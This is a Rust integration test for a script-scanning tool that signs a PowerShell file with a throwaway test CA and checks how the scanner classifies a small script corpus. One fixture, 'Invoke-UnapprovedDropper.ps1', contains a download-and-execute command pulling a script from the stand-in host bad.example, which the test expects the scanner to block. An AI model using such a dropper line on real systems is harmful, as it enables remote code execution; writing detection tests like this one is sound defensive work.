use brigalow_core::Purpose;
use brigalow_crypto::{
    authenticode, certificates, software::Software, Algorithm, DigestAlgorithm, KeyBackend,
};
use std::process::Command;

#[test]
fn brig_scan_classifies_signed_unsigned_risky_and_blocked_scripts_across_all_formats() {
    let dir = tempfile::tempdir().unwrap();
    let d = dir.path();
    let corpus = d.join("corpus");
    let reports = d.join("reports");
    std::fs::create_dir_all(&corpus).unwrap();
    std::fs::create_dir_all(&reports).unwrap();

    // Generate an ephemeral local test CA + code-signing leaf cert and sign a clean PowerShell script.
    let backend = Software::new(true).unwrap();
    let sign_key = backend
        .generate(Algorithm::Rsa3072, Purpose::Intake)
        .unwrap();
    std::fs::write(
        d.join("leaf.csr"),
        certificates::csr(&backend, &sign_key, "CN=Example IT Script Signing").unwrap(),
    )
    .unwrap();
    std::fs::write(
        d.join("ext.cnf"),
        "basicConstraints=critical,CA:FALSE\nkeyUsage=critical,digitalSignature\nextendedKeyUsage=codeSigning\n",
    )
    .unwrap();
    for args in [
        vec![
            "req",
            "-x509",
            "-newkey",
            "rsa:3072",
            "-nodes",
            "-keyout",
            "ca.key",
            "-out",
            "ca.pem",
            "-days",
            "2",
            "-subj",
            "/CN=Brigalow Test Root CA",
            "-addext",
            "basicConstraints=critical,CA:TRUE",
            "-addext",
            "keyUsage=critical,keyCertSign,cRLSign",
        ],
        vec![
            "x509",
            "-req",
            "-in",
            "leaf.csr",
            "-CA",
            "ca.pem",
            "-CAkey",
            "ca.key",
            "-CAcreateserial",
            "-outform",
            "DER",
            "-out",
            "leaf.der",
            "-days",
            "2",
            "-extfile",
            "ext.cnf",
        ],
        vec!["x509", "-in", "ca.pem", "-outform", "DER", "-out", "ca.der"],
    ] {
        let out = Command::new("openssl")
            .current_dir(d)
            .args(&args)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "openssl failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    }
    let leaf_cert = std::fs::read(d.join("leaf.der")).unwrap();
    let ca_cert = std::fs::read(d.join("ca.der")).unwrap();

    let signed_src = b"Get-Service | Where-Object Status -eq 'Running'\r\n";
    let digest = authenticode::digest(signed_src).unwrap();
    let sig = backend
        .sign_digest(&sign_key, DigestAlgorithm::Sha256, &digest)
        .unwrap();
    let signed_ps1 = authenticode::embed(signed_src, &[leaf_cert, ca_cert], &sig, None).unwrap();

    std::fs::write(corpus.join("Get-Services.ps1"), &signed_ps1).unwrap();
    std::fs::write(
        corpus.join("Audit-DiskSpace.ps1"),
        b"Get-Volume | Select-Object DriveLetter, SizeRemaining\r\n",
    )
    .unwrap();
    std::fs::write(
        corpus.join("Restart-RemoteApp.ps1"),
        b"Invoke-Command -ComputerName web01 { Restart-Service W3SVC }\r\n",
    )
    .unwrap();
    std::fs::write(
        corpus.join("Invoke-UnapprovedDropper.ps1"),
        b"$c = (New-Object Net.WebClient).DownloadString('https://bad.example/p.ps1')\r\nInvoke-Expression $c\r\n",
    )
    .unwrap();
    std::fs::write(
        corpus.join("Bad-Encoding.ps1"),
        "Write-Output 'caf\u{e9}'\n".as_bytes(),
    )
    .unwrap();

    // Run `brig scan --format json`
    let json_path = reports.join("report.json");
    let out = Command::new(env!("CARGO_BIN_EXE_brig"))
        .args([
            "scan",
            "--format",
            "json",
            "--output",
            json_path.to_str().unwrap(),
            corpus.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let parsed: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&json_path).unwrap()).unwrap();
    assert_eq!(parsed["summary"]["total"], 5);
    assert_eq!(parsed["summary"]["ready"], 1);
    assert_eq!(parsed["summary"]["blocked"], 1);
    assert_eq!(parsed["summary"]["unreadable"], 1);

    let files = parsed["files"].as_array().unwrap();
    let signed_entry = files
        .iter()
        .find(|f| f["path"] == "Get-Services.ps1")
        .unwrap();
    assert_eq!(signed_entry["signature"], "signed_authenticode");
    assert_eq!(signed_entry["signer"], "Example IT Script Signing");
    assert_eq!(signed_entry["action"], "ready");
    assert_eq!(signed_entry["submittable"], false);

    let blocked_entry = files
        .iter()
        .find(|f| f["path"] == "Invoke-UnapprovedDropper.ps1")
        .unwrap();
    assert_eq!(blocked_entry["severity"], "High");
    assert_eq!(blocked_entry["action"], "block");
    assert_eq!(blocked_entry["submittable"], false);

    // Run `brig scan --format sarif`, `csv`, and `html`
    for (fmt, ext) in [("sarif", "sarif.json"), ("csv", "csv"), ("html", "html")] {
        let p = reports.join(format!("report.{ext}"));
        let res = Command::new(env!("CARGO_BIN_EXE_brig"))
            .args([
                "scan",
                "--format",
                fmt,
                "--output",
                p.to_str().unwrap(),
                corpus.to_str().unwrap(),
            ])
            .output()
            .unwrap();
        assert!(res.status.success(), "{fmt} failed");
        let text = std::fs::read_to_string(&p).unwrap();
        assert!(!text.is_empty());
        if fmt == "html" {
            assert!(text.contains("Example IT Script Signing"));
            assert!(text.contains("Signing Readiness &amp; Backlog Report"));
            assert!(text.contains("not</strong> a compliance certification"));
        }
    }

    // Existing output file is never overwritten.
    let overwrite = Command::new(env!("CARGO_BIN_EXE_brig"))
        .args([
            "scan",
            "--format",
            "json",
            "--output",
            json_path.to_str().unwrap(),
            corpus.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(!overwrite.status.success());
}
